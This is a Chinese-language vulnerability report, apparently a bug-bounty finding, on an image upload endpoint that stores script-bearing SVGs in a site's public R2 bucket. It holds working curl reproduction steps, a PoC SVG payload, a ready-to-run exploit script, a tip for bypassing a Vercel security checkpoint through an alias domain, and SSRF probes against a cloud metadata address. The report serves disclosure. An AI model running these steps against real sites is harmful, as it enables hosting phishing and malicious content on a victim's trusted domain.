# 已认证任意主动内容上传：/api/storage/upload-image（MIME 定后缀 → 公开 R2 桶）

## 0. 一句话结论

上传点只要求「任意普通用户会话」（非管理员即可），接受 `image/svg+xml`，**落地后缀由 multipart part 的 `Content-Type` 决定（与 filename 无关）**，且对内容不做校验、不重编码：含 `<script>` 的 SVG 会原样写入站点自有的公开 Cloudflare R2 桶（`pub-<bucket>.r2.dev/uploads/<md5>.<ext>`），匿名 GET 时以 `Content-Type: image/svg+xml` + `Content-Disposition: inline` 回吐 → **服务方存储域上的任意主动内容托管**（可用于钓鱼/恶意页投递）。

定级 medium 的理由：该桶不可列举、不可匿名写，key = 文件内容 md5、不能指定路径，影响限于「已知 key 的主动内容托管」。但该桶同时是站点客服二维码的引用源（站点自用可信图床），所以不是纯"无意义上传"。

---

## 1. 前置条件

1. **任意普通用户会话**：邮箱验证通过即可，无需管理员/审核/付费；实测账号 `isAdmin:false`。
   - Cookie 名：`__Secure-better-auth.session_token`
   - 值必须带 `.<签名后缀>` 的完整形态（只截取前半段会验签失败，看起来像"没登录"）。
2. **打同 deployment 的别名域** `static.<主域>`：主域 `/api/*` 可能被 Vercel Security Checkpoint 拦 `403 + x-vercel-mitigated: challenge`（按域名生效，别名域同路径 200）。
3. **信道**：`curl --noproxy '*'` 直连。经本机/平台代理常见 TLS 握手失败（code=000）或 multipart 被改写，是本类目标第一号假阴性来源。

---

## 2. 复现步骤

### 2.0 会话自检（先确认身份边界，避免拿管理员会话误判影响面）

```bash
curl -sS -k --noproxy '*' -b jar.txt -D- "https://static.<主域>/api/auth/get-session"
```

判据：`HTTP/2 200`，body 里 `user.email` 是自己的测试账号、`emailVerified:true`；再取 `/api/user/get-user-info` 确认 `isAdmin:false`。

### 2.1 认证边界：阴性/阳性对照（两条都要做）

```bash
# 阴性：不带 cookie
curl -sS -k --noproxy '*' -X POST "https://static.<主域>/api/storage/upload-image" \
  -F 'files=@probe.txt;type=text/plain'
# => {"code":-1,"message":"no auth, please sign in"}

# 阳性：带 cookie，仍传 text/plain
curl -sS -k --noproxy '*' -b jar.txt -X POST "https://static.<主域>/api/storage/upload-image" \
  -F 'files=@probe.txt;type=text/plain'
# => {"code":-1,"message":"File probe.txt is not an image"}
```

两条一起成立才说明：**认证先于 MIME 校验，且上传点对任意登录用户开放**（而不是未授权上传）。

### 2.2 合法 PNG 基线 + 匿名回读

```bash
curl -sS -k --noproxy '*' -b jar.txt -X POST "https://static.<主域>/api/storage/upload-image" \
  -F 'files=@probe.png;type=image/png;filename=probe.png'
```

判据（200）：

```json
{"code":0,"message":"ok","data":{"urls":["https://pub-<bucket>.r2.dev/uploads/<md5>.png"],
 "results":[{"key":"<md5>.png","deduped":false}]}}
```

对返回的 URL 匿名 GET：`200` + `Content-Type: image/png`，字节/md5 与本地文件一致（证明是"原样存储"而不是重渲染）。同内容换名再传一次会返回 `deduped:true` 且 key 不变。

### 2.3 关键判据：后缀由客户端声明的 MIME 决定，与 filename 无关

| 上传 part | filename | 落地 |
|---|---|---|
| `image/png` | `x.svg` | `.png` |
| `image/svg+xml` | `shell.svg` | `.svg` |
| `image/svg+xml` | `y.html` | `.svg` |
| `image/svg+xml` | `u.svg.png` | `.svg` |

MIME 白名单实测：`image/png|jpeg|gif|webp|bmp|avif|x-icon|svg+xml` → `200 ok`；`text/html`、`application/pdf`、`text/plain` → `"File <name> is not an image"`。

顺带验证 key 不可控：`filename=../../x.png` 被忽略（key 仍是内容 md5），额外 `key`/`path`/`prefix` 字段无效 → 无路径穿越。

### 2.4 主动内容被原样写入与回吐（决定性证据）

```bash
printf '<svg xmlns="http://www.w3.org/2000/svg"><script>document.title=document.domain;alert(document.domain)</script></svg>' > poc.svg

curl -sS -k --noproxy '*' -b jar.txt -X POST "https://static.<主域>/api/storage/upload-image" \
  -F 'files=@poc.svg;type=image/svg+xml;filename=poc.svg'
# => 200 {"code":0,"message":"ok","data":{"urls":["https://pub-<bucket>.r2.dev/uploads/<key>.svg"],...}}

curl -sS -k --noproxy '*' -D- "https://pub-<bucket>.r2.dev/uploads/<key>.svg"
```

判据（匿名、零凭据）：

```
HTTP/1.1 200 OK
Content-Type: image/svg+xml
Content-Disposition: inline
Content-Length: 238

<svg ...><script>document.title=document.domain;alert(document.domain)</script>...</svg>
```

`<script>` 未被转义、未编码 → 浏览器直接打开该 URL 即执行（在 `pub-<bucket>.r2.dev` 存储域上下文）。

### 2.5 桶权限边界（防止夸大，必须实测）

```bash
BASE="https://pub-<bucket>.r2.dev"
for p in "/" "/?list-type=2" "/uploads/" "/uploads?list-type=2"; do
  curl -sS -k --noproxy '*' -o /dev/null -w "$p -> %{http_code}\n" "$BASE$p"
done
# 全部 404（无列举）

curl -sS -k --noproxy '*' -X PUT -d x "$BASE/uploads/probe.txt" -o /dev/null -w '%{http_code}\n'   # 401
```

结论：仅「已知 key 匿名 GET」，不能列、不能写、不能删 → medium。

### 2.6 影响放大：该桶是站点自用可信图床

```bash
curl -sS -k --noproxy '*' -X POST "https://static.<主域>/api/config/get-configs"
```

匿名可读的配置项中，客服二维码字段直接引用同一个桶：

```
qq_qrcode = https://pub-<bucket>.r2.dev/uploads/<key>.jpg
```

含义：站点自身页面/客服流程会从该域加载内容，攻击者可在同一域投递伪造的"客服二维码/公告图/活动图"等素材（社会工程投递面），而非孤立的匿名对象存储。

---

## 3. 常见失败原因（按出现频率排序）

| 现象 | 原因 / 处理 |
|---|---|
| `no auth, please sign in` | cookie 未带、域名不对，或 cookie 值只取了前半段（丢了 `.` 后的签名后缀 → 验签失败） |
| `File xxx is not an image` | part 的 `Content-Type` 缺失（curl 默认 `application/octet-stream`）或不在白名单；`-F 'files=@f.svg'` 不写 `;type=` 会失败 |
| `curl: (35)/(60)` / code=000 / 响应被改写 | 走了本机或平台代理 → 必须 `--noproxy '*'` |
| 上传接口 403 + `x-vercel-mitigated: challenge` | 打到了被质询的主域 → 换同 deployment 的 `static.<主域>` 或其他别名域 |
| 上传成功但回读是 `application/octet-stream` / 强制下载 | 该实例不算主动内容托管，只能按"任意文件写"降级；本条判据是 `image/svg+xml` + `inline` |
| 桶可列举 / 可匿名 PUT | 属另一档漏洞，按更高级别另立条目；本条边界不适用 |

---

## 4. 利用上限与证否项（诚实边界）

- **不是应用域 XSS**：`/_next/image?url=<我方 r2 svg>` → `400 INVALID_IMAGE_OPTIMIZE_REQUEST`；`url=<我方 r2 png>` → 200 但响应带 `CSP: script-src 'none'; sandbox`，脚本不会经图片代理在应用域执行。
- **不是 SSRF**：`/_next/image?url=http://127.0.0.1:3000/api/auth/ok`、`url=http://169.254.169.254/latest/meta-data/` 均 400 `INVALID_IMAGE_OPTIMIZE_REQUEST`，未见服务端请求校验缺陷。
- **不是任意路径写**：key = 内容 md5，无法指定文件名/目录；仅能通过内容控制 key。
- 实测约 3MB（3,000,008B）的 PNG 头+随机体上传成功，未观察到大小上限（不作为定级依据）。

---

## 5. 最小脚本

```bash
#!/usr/bin/env bash
# 用法：T=https://static.<主域> JAR=jar.txt bash upload_image_svg_poc.sh
set -u
T="${T:?}"; JAR="${JAR:?}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36'

echo "[0] session"; curl -sS -k --noproxy '*' -A "$UA" -b "$JAR" "$T/api/auth/get-session"; echo

echo "[1] neg(no cookie)"; curl -sS -k --noproxy '*' -A "$UA" -X POST "$T/api/storage/upload-image" \
  -F 'files=@probe.txt;type=text/plain'; echo

printf '<svg xmlns="http://www.w3.org/2000/svg"><script>document.title=document.domain;alert(document.domain)</script></svg>' > poc.svg
echo "[2] upload svg"; RESP=$(curl -sS -k --noproxy '*' -A "$UA" -b "$JAR" -X POST "$T/api/storage/upload-image" \
  -F 'files=@poc.svg;type=image/svg+xml;filename=poc.svg'); echo "$RESP"
URL=$(printf '%s' "$RESP" | sed -n 's/.*"urls":\["\([^"]*\)".*/\1/p')
echo "[3] anon fetch $URL"; curl -sS -k --noproxy '*' -A "$UA" -D- "$URL"
```